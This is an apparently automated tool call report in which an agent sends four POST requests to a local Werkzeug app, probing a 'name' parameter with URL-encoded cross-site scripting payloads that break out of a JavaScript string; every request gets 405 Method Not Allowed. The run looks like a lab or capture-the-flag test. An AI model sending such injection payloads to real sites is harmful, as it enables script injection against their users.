# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: probe_post_and_alert_variants
- **Call ID**: 3Ku1COr8oMVSXMigP3W7SEWn3zU

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32881
body: name=%5C%22%3Balert(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F
concurrent: 1
content-type: application/x-www-form-urlencoded
delay-seconds: 0
https: "no"
max-body-size: 8192
method: POST
paths: |-
    /page
    /page?name=%5C%22%3Balert(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F
    /page?name=alert
    /page?name=%5C%22%3Balert(%271%27)%3B%2F%2F
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 1, Delay: 0.00s, Timeout: 10s
[info] Starting sequential batch requests...
[info] [1/4] /page -> Status: 405, Size: 178 bytes
[info] [2/4] /page?name=%5C%22%3Balert(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F -> Status: 405, Size: 178 bytes
[info] [3/4] /page?name=alert -> Status: 405, Size: 178 bytes
[info] [4/4] /page?name=%5C%22%3Balert(%271%27)%3B%2F%2F -> Status: 405, Size: 178 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3619340035.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page
Status: 405
Size: 178 bytes
HTTPS: false
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 14 Dec 2026 06:48:30 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>


--- Request #2 ---
Path: /page?name=%5C%22%3Balert(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F
Status: 405
Size: 178 bytes
HTTPS: false
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 14 Dec 2026 06:48:30 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>


--- Request #3 ---
Path: /page?name=alert
Status: 405
Size: 178 bytes
HTTPS: false
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 14 Dec 2026 06:48:30 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>


--- Request #4 ---
Path: /page?name=%5C%22%3Balert(%271%27)%3B%2F%2F
Status: 405
Size: 178 bytes
HTTPS: false
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 14 Dec 2026 06:48:30 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page                                              405      178       
[info] 2      /page?name=%5C%22%3Balert(%60%5Cx58%5Cx53%5Cx...   405      178       
[info] 3      /page?name=alert                                   405      178       
[info] 4      /page?name=%5C%22%3Balert(%271%27)%3B%2F%2F        405      178       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
